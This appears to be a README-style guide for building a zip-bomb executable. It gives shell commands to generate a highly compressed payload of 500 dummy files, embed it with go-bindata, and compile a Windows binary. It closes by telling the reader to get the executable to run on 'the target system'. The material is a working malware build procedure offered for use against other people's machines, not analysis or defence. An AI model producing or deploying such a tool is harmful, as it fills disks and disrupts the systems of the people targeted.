Here's a very straight forward guide on how to use this:

1. Generate a suitable payload:
```shell-session
$ ./payloadgen.bash
USAGE: payloadgen.bash [UNIT SIZE] [COPIES]

Generates a zip file as a payload for a zip-bomb
   UNIT SIZE            Size of the unit dummy file inside the payload
   COPIES               Specifies how many dummy files the payload should contain


$ ./payloadgen.bash 10000000 500
...
Payload size: 4.8M      ./payload_500.zip
```

<br>

2. You're gonna be needing [`go-bindata`](https://github.com/go-bindata/go-bindata) for this; generate a data binding for the main program:
```shell-session
$ go-bindata -o payload.go payload_500.zip
```

<be>

3. Now, (if necessary) make changes to the `placePayload` function in `zipbomb.go`
4. Build the program for suitable target system:

```shell-session
$ GOOS=windows go build zipbomb.go payload.go
$ rm payload.go payload_500.zip

## Checking executable size:
$ du -h zipbomb.exe
2.4M    zipbomb.exe
```


Done! Now all you need to do is get this executable to execute on the target system